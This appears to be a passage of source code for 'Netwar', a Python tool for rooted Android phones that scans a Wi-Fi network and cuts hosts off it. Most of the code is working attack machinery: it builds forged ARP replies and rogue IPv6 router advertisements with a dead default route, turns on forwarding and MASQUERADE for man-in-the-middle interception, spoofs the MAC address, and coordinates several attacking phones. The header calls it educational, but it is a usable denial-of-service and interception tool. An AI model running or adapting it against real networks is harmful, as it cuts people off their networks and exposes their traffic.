#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Netwar - educational wireless security testing tool for ROOTED Android
(Termux).

Finds the hosts on a Wi-Fi and cuts them at the ARP layer so a network can be
tested for resilience. Only use it on networks you own or have written
permission to test.

Implements the behaviours from info.txt:
  * balanced sharding: targets sorted by IP, owns positions where pos % agents == index
  * two-way forged ARP replies, one batch per cycle, per-target jitter
  * IPv6 router advertisement of a dead default route every 10s
  * forwarding control + iptables MASQUERADE for MITM mode
  * PID file, termux-wake-lock, timestamped log file, 30s status line
  * UNPOISONABLE detection (target keeps re-ARPing for the gateway)
  * survives a Wi-Fi drop: waits for carrier and re-resolves the gateway

Plus, from the later requirements:
  * never cuts a device that is itself running Netwar; the agent guard uses
    coordinator heartbeats, unicast probes and a persistent registry, and
    coordinator heartbeats + unicast probes + a persistent registry)
  * `--index auto` splits the target list across however many phones are
    actually running, so one phone alone still cuts the whole network

Usage:
    netwar                          # cut everything this phone owns
    netwar --only 192.168.1.108     # cut one host (testing)
    netwar --ready                  # join the lobby, cut nothing yet
    netwar --status / --restore     # inspect / undo

While the live view is up, commands can be typed at the bottom of the screen:
status, pause, resume, rescan, cut IP, restore IP, protect IP, start, stop,
quit.
"""

import argparse
import atexit
import binascii
import errno
import glob
import ipaddress
import json
import os
import random
import re
import select
import shlex
import shutil
import signal
import socket
import struct
import subprocess
import sys
import threading
import time

try:
    import fcntl
except ImportError:          # volume keys need /dev/input (Android only)
    fcntl = None

try:
    import termios
    import tty
except ImportError:          # no POSIX terminal (desktop fallback)
    termios = tty = None

VERSION = "3.2.7"
NAME = "Netwar"

ETH_P_ARP = 0x0806
ETH_P_IPV6 = 0x86DD
ARP_REQ, ARP_REP = 1, 2
IPPROTO_ICMPV6 = 58
RA_LIFETIME_S = 30
RA_PREFIX6 = "fd00:dead:beef::"
RA_ROUTER6 = "fd00:dead:beef::1"
BCAST_MAC = "ff:ff:ff:ff:ff:ff"
ZERO_MAC = "00:00:00:00:00:00"

def _run_dir():
    """Writable runtime dir: /data/local/tmp as root, else $TMPDIR or /tmp.

    The laptop has no /data/local/tmp and an unrooted Termux cannot write
    there, so the sensor mode and the PC build fall back to a temp dir. On a
    rooted phone the first entry wins, so every existing path is unchanged.
    """
    opts = ["/data/local/tmp", os.environ.get("TMPDIR")]
    if os.environ.get("PREFIX"):
        opts.append(os.path.join(os.environ["PREFIX"], "tmp"))
    opts.append("/tmp")
    for d in opts:
        if d and os.path.isdir(d) and os.access(d, os.W_OK):
            return d
    return "/data/local/tmp"


RUNDIR = _run_dir()
SOCK_PATH = os.path.join(RUNDIR, "netcutd.sock")
PID_PATH = os.path.join(RUNDIR, "netcutd.pid")
AGENT_DB = os.path.join(RUNDIR, "netcut.agents")
DEF_LOG = os.path.join(RUNDIR, "netcutd.log")
COORD_PORT = 5599
COORD_MAGIC = "netcutd2"
UPDATE_PORT = COORD_PORT + 1
UPDATE_MAGIC = b"NETWAR1\n"
UPDATE_MAX = 2 * 1024 * 1024
HOST_PORT = UPDATE_PORT + 1
HOST_MAGIC = b"NETWARH1\n"
HOST_MAX = 1024 * 1024

# Drawn at the top of the live view when the terminal is wide enough.
BANNER = [
    "##   ## ######  ######  ##   ##   ###   #####  ",
    "###  ## ##       ##    ##   ##  ## ##  ##  ## ",
    "## # ## ####     ##    ## # ## ##   ## #####  ",
    "##  ### ##       ##    ### ### ####### ## ##  ",
    "##   ## ######   ##    ##   ## ##   ## ##  ##  ",
]


# ---------------------------------------------------------------------------
# utilities
# ---------------------------------------------------------------------------

class Log(object):
    def __init__(self, path=None):
        self.path = path
        self.lock = threading.Lock()
        self.quiet = False        # True while the full-screen UI owns stdout

    def __call__(self, msg):
        line = "[%s] %s" % (time.strftime("%H:%M:%S"), msg)
        with self.lock:
            if not self.quiet:
                sys.stdout.write(line + "\n")
                sys.stdout.flush()
            if self.path:
                try:
                    with open(self.path, "a") as f:
                        f.write("%s %s\n" % (time.strftime("%Y-%m-%d"), line))
                except Exception:
                    pass


log = Log()


def shell(cmd, timeout=15):
    sh_bin = "/system/bin/sh" if os.path.exists("/system/bin/sh") else "sh"
    # Magisk's su starts us with a minimal PATH. Without this, `ip` and
    # `iptables` are "not found" and the engine dies with "no usable IPv4
    # interface found" when it is launched from a widget instead of a login
    # shell.
    env = dict(os.environ)
    extra = "/system/bin:/system/xbin:/sbin:/product/bin:/vendor/bin"
    env["PATH"] = extra + (":" + env["PATH"] if env.get("PATH") else "")
    try:
        p = subprocess.run([sh_bin, "-c", cmd], stdout=subprocess.PIPE,
                           stderr=subprocess.DEVNULL, timeout=timeout, env=env)
        return p.stdout.decode("utf-8", "replace")
    except Exception:
        return ""


def mac_to_bytes(mac):
    parts = mac.split(":")
    if len(parts) != 6:
        raise ValueError("bad mac %r" % mac)
    return bytes(int(p, 16) for p in parts)


def bytes_to_mac(b):
    return ":".join("%02x" % x for x in b)


def is_root():
    try:
        return os.geteuid() == 0
    except Exception:
        return False


def is_android():
    return os.path.exists("/system/build.prop")


def wakelock(on):
    """Keep the CPU and Wi-Fi alive while the screen is off (Android only).

    A widget launch runs as root with a minimal environment, where the
    Termux helper is not on PATH and the app's own wakelock never runs, so
    the attack stalled as soon as the display slept. The kernel wake_lock
    interface (root) is the fallback that keeps it running; released on
    quit.
    """
    if not is_android():
        return False
    helper = "termux-wake-lock" if on else "termux-wake-unlock"
    path = "/sys/power/" + ("wake_lock" if on else "wake_unlock")
    done = False
    for exe in (helper,
                "/data/data/com.termux/files/usr/bin/" + helper):
        if os.path.exists(exe):
            shell("%s >/dev/null 2>&1" % exe)
            done = True
    try:
        with open(path, "w") as f:
            f.write("netwar\n")
        done = True
    except Exception:
        pass
    return done


def device_kind(can_cut):
    """The three lobby roles: su-phone (rooted), phone (sensor), laptop."""
    if is_android():
        return "su-phone" if can_cut else "phone"
    return "laptop"


def peer_kind(peer):
    """A peer's role; older builds only carried cap, so infer from that."""
    kind = peer.get("kind")
    if kind in ("su-phone", "phone", "laptop"):
        return kind
    if isinstance(kind, str) and kind.strip():
        # The T-Embed reports "esp32"; any sensor may name itself. Display
        # only - roles never grant a shard, the cap does.
        return kind.strip()[:12]
    return "su-phone" if peer.get("cap", "cut") == "cut" else "phone"


def boot_id():
    try:
        with open("/proc/sys/kernel/random/boot_id") as f:
            return f.read().strip()
    except Exception:
        return ""


def random_mac():
    """A random, locally administered unicast MAC (no vendor OUI)."""
    return "02:" + ":".join("%02x" % random.randrange(256) for _ in range(5))


def read_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as f:
            mac = f.read().strip().lower()
        mac_to_bytes(mac)
        return mac
    except Exception:
        return None


def restore_leftover_mac():
    """Put back a MAC left changed by a Netwar that was killed hard."""
    path = os.path.join(RUNDIR, "netcut.mac")
    try:
        with open(path) as f:
            iface, mac, bid = f.read().split(None, 2)
    except Exception:
        return
    if bid.strip() == boot_id() and read_mac(iface) != mac.lower():
        shell("ip link set %s down" % iface)
        shell("ip link set %s address %s" % (iface, mac))
        shell("ip link set %s up" % iface)
        log("identity: restored MAC %s left by a killed Netwar" % mac)
    try:
        os.unlink(path)
    except OSError:
        pass


class MacSpoof(object):
    """Random MAC identity while Netwar runs, real MAC back on quit.

    Android 10+ re-randomizes the Wi-Fi MAC itself, and most vendor drivers
    silently undo `ip link set address` on a live interface (verified on the
    test phones). The identity every lobby sees is therefore always random,
    and the interface MAC is only touched when --spoof-hw is given and the
    driver accepts it - it is always written back when Netwar exits.
    """

    def __init__(self, iface, real_mac, enabled=True):
        self.iface = iface
        self.real_mac = (real_mac or "").lower()
        self.identity = random_mac()
        self.enabled = enabled
        self.hw_changed = False

    def apply(self, hw=False):
        if not self.enabled:
            self.identity = self.real_mac or self.identity
            return False
        if not hw or not is_root() or not self.real_mac:
            return False
        if self.real_mac.startswith("02:"):
            # already a private address: changing it would only cost the
            # association and gain nothing
            return False
        shell("ip link set %s down" % self.iface)
        shell("ip link set %s address %s" % (self.iface, self.identity))
        shell("ip link set %s up" % self.iface)
        self.hw_changed = read_mac(self.iface) == self.identity
        if self.hw_changed:
            try:
                with open(os.path.join(RUNDIR, "netcut.mac"), "w") as f:
                    f.write("%s %s %s\n"
                            % (self.iface, self.real_mac, boot_id()))
            except Exception:
                pass
        return self.hw_changed

    def restore(self):
        if not self.hw_changed:
            return False
        shell("ip link set %s down" % self.iface)
        shell("ip link set %s address %s" % (self.iface, self.real_mac))
        shell("ip link set %s up" % self.iface)
        self.hw_changed = False
        try:
            os.unlink(os.path.join(RUNDIR, "netcut.mac"))
        except OSError:
            pass
        return read_mac(self.iface) == self.real_mac


def human_dur(sec):
    sec = int(max(0, sec))
    if sec < 60:
        return "%ds" % sec
    if sec < 3600:
        return "%dm%02ds" % (sec // 60, sec % 60)
    return "%dh%02dm" % (sec // 3600, (sec % 3600) // 60)


def ipkey(ip):
    try:
        return tuple(int(x) for x in ip.split("."))
    except Exception:
        return (999, 999, 999, 999)


def terminal_size(fallback=(80, 24)):
    """The terminal's own size, never one inherited from the environment.

    shutil.get_terminal_size() prefers COLUMNS/LINES. A host that hands its
    screen to an inline app (tui-desktop shrinks the pty to the rows above its
    taskbar) leaves those variables describing the outer window, so a frame
    built on them is taller than the terminal and every repaint scrolls the
    header off. The pty's winsize is the size that matches the screen.
    """
    for fd in (1, 0, 2):
        try:
            size = os.get_terminal_size(fd)
        except OSError:
            continue
        if size.columns > 0 and size.lines > 0:
            return size
    try:
        return shutil.get_terminal_size(fallback)
    except OSError:
        return os.terminal_size(fallback)


def expand_targets(item, net):
    out = set()
    item = (item or "").strip()
    if not item:
        return out
    if "/" in item:
        try:
            for h in ipaddress.ip_network(item, strict=False).hosts():
                out.add(str(h))
        except ValueError:
            pass
        return out
    if item.count(".") == 3:
        out.add(item)
        return out
    base = str(net.network_address).rsplit(".", 1)[0]
    if item.isdigit():
        out.add("%s.%s" % (base, item))
    elif item.startswith("."):
        out.add("%s%s" % (base, item))
    return out


def version_tuple(ver):
    """'3.0.0' -> (3, 0, 0) so versions compare numerically, not as text."""
    return tuple(int(x) for x in re.findall(r"\d+", str(ver))[:4]) or (0,)


def engine_path():
    """The real netwar.py, even when started through the netcut.py shim."""
    here = os.path.dirname(os.path.abspath(__file__))
    p = os.path.join(here, "netwar.py")
    return p if os.path.exists(p) else os.path.abspath(__file__)


def parse_version(data):
    m = re.search(rb'^VERSION = "([0-9.]+)"', data, re.M)
    return m.group(1).decode() if m else None


def csum16(data):
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


# ---------------------------------------------------------------------------
# network facts
# ---------------------------------------------------------------------------

class NetInfo(object):
    # Interfaces that are never the Wi-Fi under test. `lo` used to be the
    # last-resort fallback: a daemon started while the Wi-Fi was still
    # re-associating latched onto 127.0.0.1 and then ran there for good, so
    # every peer was outside its net and the phone was a ghost in the lobby.
    # USB tethering is the laptop's cable, not the target network.
    BAD_PREFIX = ("lo", "dummy", "rmnet", "rndis", "usb", "ccmni", "p2p",
                  "sit", "ip6tnl", "tun", "tap")

    def __init__(self, iface=None):
        self.iface = iface
        # A widget launch can beat Wi-Fi to the punch right after boot or a
        # reconnect, when only loopback has an address yet. Wait for a real
        # interface instead of falling back to lo.
        for attempt in range(20 if iface is None else 1):
            if not self.iface:
                self.iface = self._pick_iface()
            if self.iface:
                try:
                    self.ip, self.plen = self._addr(self.iface)
                    break
                except RuntimeError:
                    if iface is not None:
                        raise
                    self.iface = None
            if attempt == 0:
                log("waiting for Wi-Fi (no usable IPv4 interface yet) ...")
            if attempt < 19:
                time.sleep(1.0)
        if not self.iface:
            raise RuntimeError(
                "no usable IPv4 interface found (Wi-Fi off, or not root / "
                "`ip` not on PATH)")
        self.ip, self.plen = self._addr(self.iface)
        self.net = ipaddress.ip_network("%s/%d" % (self.ip, self.plen), strict=False)
        self.mac = self._mac(self.iface)
        self.gw_ip = self._gateway(self.iface)
        self.gw_mac = None
        self.bcast = str(self.net.broadcast_address)
        # the network this device is on - the one being cut - so the
        # dashboards can show it as TARGET WI-FI instead of their own AP
        self.ssid = self._ssid(self.iface)

    def _options(self):
        out, res = shell("ip -o -4 addr show"), []
        for line in out.splitlines():
            f = line.split()
            if "inet" not in f:
                continue
            try:
                i = f.index("inet")
                res.append((f[1].rstrip(":"), f[i + 1].split("/")[0],
                            int(f[i + 1].split("/")[1])))
            except (ValueError, IndexError):
                continue
        if not res:
            res = self._options_proc()
        return res

    def _options_proc(self):
        """Interface/address fallback when `ip` is blocked (unrooted app).

        Android 10+ denies netlink to apps, so `ip addr` can return nothing
        even though Wi-Fi is up. A connected UDP socket gives the local IPv4
        without sending a packet; /proc/net/route gives the interface and
        mask. A sensor only needs this much - it never forges frames.
        """
        ip = None
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 53))
            ip = s.getsockname()[0]
            s.close()
        except OSError:
            pass
        iface, plen = None, 24
        try:
            ip_int = struct.unpack("<L", socket.inet_aton(ip))[0] if ip else 0
            with open("/proc/net/route") as fh:
                next(fh)
                for line in fh:
                    f = line.split()
                    if len(f) < 8:
                        continue
                    # Iface Destination Gateway Flags RefCnt Use Metric Mask
                    if f[1] == "00000000" and f[7] == "00000000":
                        iface = f[0]
                        break
                    mask = int(f[7], 16)
                    if ip_int and mask and (ip_int & mask) == int(f[1], 16):
                        iface, plen = f[0], bin(mask).count("1")
        except Exception:
            pass
        if not iface:
            try:
                for name in sorted(os.listdir("/sys/class/net")):
                    if name.startswith(("wlan", "ap", "eth")):
                        iface = name
                        break
            except OSError:
                pass
        if not iface and ip:
            # Android phones use wlan0; this also covers a blocked /sys
            iface = "wlan0"
        return [(iface, ip, plen)] if iface and ip else []

    @staticmethod
    def _usable(opt):
        """A real Wi-Fi/Ethernet link - never loopback or a USB tether."""
        name, ip, _plen = opt
        if not name or name.startswith(NetInfo.BAD_PREFIX):
            return False
        try:
            return not ipaddress.ip_address(ip).is_loopback
        except ValueError:
            return False

    def _pick_iface(self):
        opts = [o for o in self._options() if self._usable(o)]
        if not opts:
            return None
        defaulted = []
        for line in shell("ip route show table all").splitlines():
            m = re.match(r"default via \S+ dev (\S+)", line.strip())
            if m:
                defaulted.append(m.group(1))
        for want in defaulted:
            for name, ip, plen in opts:
                if name == want and name.startswith(("wlan", "ap", "eth")):
                    return name
        for name, ip, plen in opts:
            if name.startswith("wlan"):
                return name
        return opts[0][0]

    def _ssid(self, iface=None):
        """SSID of the network this device is on (best effort).

        `iw` is not present everywhere (Termux usually has no wireless
        tools), so an empty value is normal: the dashboards then fall back
        to their own station/uplink SSID.
        """
        for cmd in ("iw dev %s link" % (iface or self.iface), "iwgetid -r"):
            out = shell(cmd)
            m = re.search(r"SSID:\s*(.+)", out)
            if m:
                return m.group(1).strip()
            if "iwgetid" in cmd and out.strip():
                return out.strip().splitlines()[0].strip()
        return ""

    def _addr(self, iface):
        for name, ip, plen in self._options():
            if name == iface:
                return ip, plen
        raise RuntimeError("interface %s has no IPv4 address" % iface)

    def _mac(self, iface):
        try:
            with open("/sys/class/net/%s/address" % iface) as f:
                mac = f.read().strip()
            mac_to_bytes(mac)
            return mac
        except Exception:
            pass
        for line in shell("ip link show dev %s" % iface).splitlines():
            m = re.search(r"link/ether ([0-9a-f:]{17})", line)
            if m:
                return m.group(1)
        if not is_root():
            # Android 10+ hides the interface MAC from apps. A sensor never
            # forges frames, so a stable locally-administered identity is
            # enough for the lobby (and keeps the agent id consistent).
            h = binascii.crc32(iface.encode()) & 0xFFFFFFFF
            return "02:00:%02x:%02x:%02x:%02x" % (
                (h >> 24) & 0xFF, (h >> 16) & 0xFF,
                (h >> 8) & 0xFF, h & 0xFF)
        raise RuntimeError("cannot read MAC of %s (need root)" % iface)

    def _gateway(self, iface):
        for line in shell("ip route show table all").splitlines():
            m = re.match(r"default via (\d+\.\d+\.\d+\.\d+) dev (\S+)", line.strip())
            if m and m.group(2) == iface:
                return m.group(1)
        try:
            with open("/proc/net/route") as fh:
                next(fh)
                for line in fh:
                    f = line.split()
                    if len(f) >= 3 and f[1] == "00000000":
                        return socket.inet_ntoa(struct.pack("<L", int(f[2], 16)))
        except Exception:
            pass
        return str(self.net.network_address + 1)

    def refresh(self):
        """Re-read the interface address after a Wi-Fi re-association.

        Android re-randomizes the Wi-Fi MAC and hands out a new DHCP lease on
        every reconnect. A daemon that keeps its start-up address then
        advertises - and forges ARP from - an IP/MAC pair that no longer
        exists, which every other lobby lists as a device that is not there.

        It also re-picks the interface: a daemon that came up on lo (Wi-Fi
        still associating) used to stay on 127.0.0.1 forever, so the phone
        never rejoined the lobby even after the Wi-Fi was back.
        """
        names = [n for n, _ip, _plen in self._options()]
        if self.iface not in names or not self._usable(
                (self.iface, self.ip, self.plen)):
            new = self._pick_iface()
            if new and new != self.iface:
                log("interface %s is not usable - switching to %s"
                    % (self.iface, new))
                self.iface = new
                self.gw_mac = None
                try:
                    self.ip, self.plen = self._addr(new)
                    self.mac = self._mac(new)
                except Exception:
                    return False
                self.net = ipaddress.ip_network(
                    "%s/%d" % (self.ip, self.plen), strict=False)
                self.bcast = str(self.net.broadcast_address)
                self.gw_ip = self._gateway(new)
                self.ssid = self._ssid(new)
                return True
        try:
            ip, plen = self._addr(self.iface)
        except Exception:
            return False
        try:
            mac = self._mac(self.iface)
        except Exception:
            mac = self.mac
        if (ip, plen, mac) == (self.ip, self.plen, self.mac):
            return False
        self.ip, self.plen, self.mac = ip, plen, mac
        self.net = ipaddress.ip_network("%s/%d" % (ip, plen), strict=False)
        self.bcast = str(self.net.broadcast_address)
        self.ssid = self._ssid(self.iface)
        return True

    def carrier_up(self):
        try:
            with open("/sys/class/net/%s/carrier" % self.iface) as f:
                return f.read().strip() == "1"
        except Exception:
            return True

    def link_local(self):
        out = shell("ip -6 -o addr show dev %s scope link" % self.iface)
        m = re.search(r"inet6 (fe80:[0-9a-f:]+)/", out)
        if m:
            return m.group(1)
        b = mac_to_bytes(self.mac)
        eui = bytes([b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]])
        return "fe80::" + ":".join("%x" % ((eui[i] << 8) | eui[i + 1])
                                   for i in (0, 2, 4, 6))


# ---------------------------------------------------------------------------
# raw packet plumbing
# ---------------------------------------------------------------------------

def arp_frame(eth_dst, eth_src, op, sha, spa, tha, tpa):
    return (mac_to_bytes(eth_dst) + mac_to_bytes(eth_src) +
            struct.pack("!H", ETH_P_ARP) +
            struct.pack("!HHBBH", 1, 0x0800, 6, 4, op) +
            mac_to_bytes(sha) + socket.inet_aton(spa) +
            mac_to_bytes(tha) + socket.inet_aton(tpa))


def ra_frame(src_mac, src6, dst_mac=None, withdraw=False):
    """Router advertisement for a dead default route.

    The advertisement names a router and prefix that do not exist, with a
    short lifetime and high preference, so a host installs a dead default
    instead of keeping the working one until the next real advertisement.
    `withdraw` zeroes both lifetimes, removing the dead default on restore.

    With `dst_mac` the frame is unicast to one target (the IPv6 destination
    stays ff02::1). Sending it to the all-nodes multicast address instead
    made every phone on the Wi-Fi - including the attacker - process it.
    """
    lifetime = 0 if withdraw else RA_LIFETIME_S
    valid = 0 if withdraw else RA_LIFETIME_S * 2
    preferred = 0 if withdraw else RA_LIFETIME_S
    pio = (bytes([3, 4, 64]) + bytes([0 if withdraw else 0xC0]) +
           struct.pack("!III", valid, preferred, 0) +
           socket.inet_pton(socket.AF_INET6, RA_PREFIX6))
    body = (struct.pack("!BBHBBHII", 134, 0, 0, 64, 0x01, lifetime, 0, 0) +
            pio)
    src = socket.inet_pton(socket.AF_INET6, src6)
    dst = socket.inet_pton(socket.AF_INET6, "ff02::1")
    pseudo = src + dst + struct.pack("!I", len(body)) + b"\x00\x00\x00" + \
        bytes([IPPROTO_ICMPV6])
    ck = csum16(pseudo + body)
    body = body[:2] + struct.pack("!H", ck) + body[4:]
    ip6 = (struct.pack("!I", 0x60000000) + struct.pack("!H", len(body)) +
           bytes([IPPROTO_ICMPV6, 255]) + src + dst)
    eth = (mac_to_bytes(dst_mac or "33:33:00:00:00:01") +
           mac_to_bytes(src_mac) + struct.pack("!H", ETH_P_IPV6))
    return eth + ip6 + body


class ArpSock(object):
    def __init__(self, iface):
        self.sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                                  socket.htons(ETH_P_ARP))
        self.sock.bind((iface, 0))
        self.sent = 0
        self.errors = 0

    def send(self, frame):
        try:
            self.sock.send(frame)
            self.sent += 1
            return True
        except OSError:
            self.errors += 1
            return False

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


def arp_neigh(iface):
    table = {}
    for line in shell("ip neigh show dev %s" % iface).splitlines():
        f = line.split()
        # `ip neigh` prints "IP dev IFACE lladdr MAC STATE"; older toybox
        # builds print "IP lladdr MAC". Accept both, and skip FAILED rows.
        if len(f) >= 5 and f[3] == "lladdr":
            mac = f[4]
        elif len(f) >= 3 and f[1] == "lladdr":
            mac = f[2]
        else:
            continue
        if re.match(r"^[0-9a-f:]{17}$", mac.lower()) and mac != ZERO_MAC:
            table[f[0]] = mac.lower()
    try:
        with open("/proc/net/arp") as fh:
            next(fh)
            for line in fh:
                f = line.split()
                # IP HW-type Flags HW-address Mask Device. A stale or
                # incomplete row (flag bit 0x2 clear) can still carry the
                # MAC of a device that has since left - resolving it would
                # poison a MAC that is no longer on the network.
                if len(f) < 6 or f[3] == ZERO_MAC:
                    continue
                try:
                    if int(f[2], 16) & 0x2 == 0:
                        continue
                except ValueError:
                    continue
                table[f[0]] = f[3].lower()
    except Exception:
        pass
    return table


def arp_scan(iface, my_ip, my_mac, net, timeout=1.5):
    s = ArpSock(iface)
    s.sock.setblocking(False)
    hosts = list(net.hosts())[:1024]
    for ip in hosts:
        if str(ip) != my_ip:
            s.send(arp_frame(BCAST_MAC, my_mac, ARP_REQ, my_mac, my_ip,
                             ZERO_MAC, str(ip)))
    found = {}
    deadline = time.time() + timeout
    while time.time() < deadline:
        r, _, _ = select.select([s.sock], [], [], 0.05)
        if not r:
            continue
        try:
            data = s.sock.recv(2048)
        except OSError:
            continue
        if len(data) < 42:
            continue
        spa = socket.inet_ntoa(data[28:32])
        sha = bytes_to_mac(data[22:28])
        if spa == my_ip or sha == ZERO_MAC:
            continue
        if ipaddress.ip_address(spa) in net:
            found[spa] = sha
    s.close()
    return found


def ping_sweep(net, timeout=1.0, workers=64):
    """Find hosts without raw sockets: one ping per address, in parallel.

    An unrooted phone (or the laptop without sudo) cannot send ARP, so this
    is its sweep. MACs are unknown - a rooted peer resolves each reported IP
    and does the cutting.
    """
    ping = shutil.which("ping")
    if not ping and os.path.exists("/system/bin/ping"):
        ping = "/system/bin/ping"
    if not ping:
        return {}
    hosts = [str(h) for h in list(net.hosts())[:1024]]
    found, lock, queue = {}, threading.Lock(), list(hosts)

    def worker():
        while True:
            with lock:
                if not queue:
                    return
                ip = queue.pop()
            try:
                rc = subprocess.call(
                    [ping, "-c", "1", "-W", "1", "-n", ip],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    timeout=timeout + 1.5)
            except Exception:
                rc = 1
            if rc == 0:
                with lock:
                    found[ip] = ""

    threads = [threading.Thread(target=worker, daemon=True)
               for _ in range(min(workers, len(hosts) or 1))]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=timeout + 3.0)
    return found


def resolve_mac(iface, my_mac, my_ip, target_ip, tries=3):
    for _ in range(tries):
        t = arp_neigh(iface)
        if target_ip in t:
            return t[target_ip]
        s = ArpSock(iface)
        s.sock.setblocking(False)
        s.send(arp_frame(BCAST_MAC, my_mac, ARP_REQ, my_mac, my_ip,
                         ZERO_MAC, target_ip))
        deadline = time.time() + 0.5
        while time.time() < deadline:
            r, _, _ = select.select([s.sock], [], [], 0.05)
            if not r:
                continue
            try:
                data = s.sock.recv(2048)
            except OSError:
                continue
            if len(data) >= 42 and socket.inet_ntoa(data[28:32]) == target_ip:
                s.close()
                return bytes_to_mac(data[22:28])
        s.close()
    return None


# ---------------------------------------------------------------------------
# agent registry / probe (never cut another attacking phone)
# ---------------------------------------------------------------------------

class AgentRegistry(object):
    def __init__(self, path=AGENT_DB):
        self.path = path
        self.by_ip, self.by_mac = {}, {}
        self.lock = threading.Lock()
        try:
            with open(path) as f:
                d = json.load(f)
            self.by_ip = dict(d.get("ip", {}))
            self.by_mac = dict(d.get("mac", {}))
        except Exception:
            pass

    def save(self):
        try:
            tmp = self.path + ".tmp"
            with open(tmp, "w") as f:
                json.dump({"ip": self.by_ip, "mac": self.by_mac}, f)
            os.replace(tmp, self.path)
        except Exception:
            pass

    def remember(self, ip=None, mac=None):
        with self.lock:
            now = time.time()
            if ip:
                self.by_ip[ip] = now
            if mac:
                self.by_mac[mac] = now
            self.save()

    def is_agent(self, ip=None, mac=None):
        with self.lock:
            return bool((ip and ip in self.by_ip) or (mac and mac in self.by_mac))


def probe_agents(ips, timeout=0.6):
    ips = [i for i in ips if i]
    if not ips:
        return {}
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    s.setblocking(False)
    pkt = json.dumps({"magic": COORD_MAGIC, "q": "who"}).encode()
    for ip in ips:
        try:
            s.sendto(pkt, (ip, COORD_PORT))
        except OSError:
            pass
    hits, deadline = {}, time.time() + timeout
    while time.time() < deadline:
        r, _, _ = select.select([s], [], [], 0.05)
        if not r:
            continue
        try:
            data, addr = s.recvfrom(2048)
        except OSError:
            continue
        try:
            msg = json.loads(data.decode("utf-8", "replace"))
        except Exception:
            continue
        if msg.get("magic") == COORD_MAGIC and msg.get("a") == "agent":
            hits[addr[0]] = msg.get("mac")
    s.close()
    return hits


# ---------------------------------------------------------------------------
# forwarding / firewall
# ---------------------------------------------------------------------------

class ForwardCtl(object):
    PATH = "/proc/sys/net/ipv4/ip_forward"

    def __init__(self):
        self.orig, self.cur = None, None

    def read(self):
        try:
            with open(self.PATH) as f:
                return f.read().strip()
        except Exception:
            return "1"

    def write(self, val):
        try:
            with open(self.PATH, "w") as f:
                f.write(str(val))
            self.cur = str(val)
            return True
        except Exception as e:
            log("warning: cannot write ip_forward (%s)" % e)
            return False

    def block(self):
        if self.orig is None:
            self.orig = self.read()
        self.write(0)

    def allow(self):
        if self.orig is None:
            self.orig = self.read()
        self.write(1)

    def restore(self):
        if self.orig is not None and self.cur != self.orig:
            self.write(self.orig)


class Firewall(object):
    """iptables rules for MITM mode; only ever removes what it added."""

    def __init__(self, iface):
        self.iface = iface
        self.added = []

    def _run(self, args):
        return shell("iptables " + args)

    def _present(self, args):
        # -C prints nothing on success, so only the exit status answers this.
        # Reading stdout made every start append another MASQUERADE rule.
        return shell("iptables %s >/dev/null 2>&1 && echo PRESENT || echo ABSENT"
                     % args).strip() == "PRESENT"

    def up(self):
        nat = "-t nat -C POSTROUTING -o %s -j MASQUERADE" % self.iface
        if not self._present(nat):
            self._run("-t nat -A POSTROUTING -o %s -j MASQUERADE" % self.iface)
            self.added.append(nat)
        self._run("-P FORWARD ACCEPT")
        check = self._run("-S FORWARD")
        log("FORWARD chain: %s" % check.strip().splitlines()[:2])
        if "ACCEPT" not in check:
            log("warning: FORWARD policy is not ACCEPT")

    def down(self):
        for rule in self.added:
            self._run(rule.replace("-C", "-D"))
        self.added = []


# ---------------------------------------------------------------------------
# IPv6 router-advertisement suppression
# ---------------------------------------------------------------------------

class QuietMode(object):
    """Silence every app that is not Netwar while it runs (Android only).

    Only the coordination/update ports (UDP 5599, TCP 5600-5601), loopback
    and ICMP stay open. Everything else an app tries to send is dropped, so
    the radio stops waking up for background chatter. The rules live in
    their own chain, so quitting removes exactly what this instance added.
    """

    CHAIN = "NETWAR_QUIET"
    MARK = os.path.join(RUNDIR, "netwar.quiet")

    def __init__(self, enabled=True):
        self.enabled = enabled
        self.up = False

    def apply(self):
        if not self.enabled or not is_root() or not is_android():
            return False
        shell("iptables -N %s >/dev/null 2>&1" % self.CHAIN)
        shell("iptables -F %s >/dev/null 2>&1" % self.CHAIN)
        rules = [
            "-A %s -o lo -j RETURN" % self.CHAIN,
            "-A %s -p udp --sport 5599 -j RETURN" % self.CHAIN,
            "-A %s -p udp --dport 5599 -j RETURN" % self.CHAIN,
            "-A %s -p tcp --sport 5600:5601 -j RETURN" % self.CHAIN,
            "-A %s -p tcp --dport 5600:5601 -j RETURN" % self.CHAIN,
            # DHCP/DHCPv6 must stay open: without them a phone that
            # re-associated cannot renew its lease, so Android kept dropping
            # and rejoining the Wi-Fi for as long as Netwar ran.
            "-A %s -p udp --dport 67 -j RETURN" % self.CHAIN,
            "-A %s -p udp --sport 68 -j RETURN" % self.CHAIN,
            "-A %s -p udp --dport 547 -j RETURN" % self.CHAIN,
            "-A %s -p udp --sport 546 -j RETURN" % self.CHAIN,
            "-A %s -p icmp -j RETURN" % self.CHAIN,
            "-A %s -j DROP" % self.CHAIN,
        ]
        for r in rules:
            if shell("iptables %s >/dev/null 2>&1; echo $?" % r).strip() != "0":
                log("quiet mode: rule failed: %s" % r)
        if shell("iptables -C OUTPUT -j %s >/dev/null 2>&1; echo $?"
                 % self.CHAIN).strip() != "0":
            shell("iptables -I OUTPUT 1 -j %s" % self.CHAIN)
        self.up = True
        try:
            with open(self.MARK, "w") as f:
                f.write(boot_id() + "\n")
        except OSError:
            pass
        return True

    def down(self):
        if not self.up and not os.path.exists(self.MARK):
            return False
        shell("iptables -D OUTPUT -j %s >/dev/null 2>&1" % self.CHAIN)
        shell("iptables -F %s >/dev/null 2>&1" % self.CHAIN)
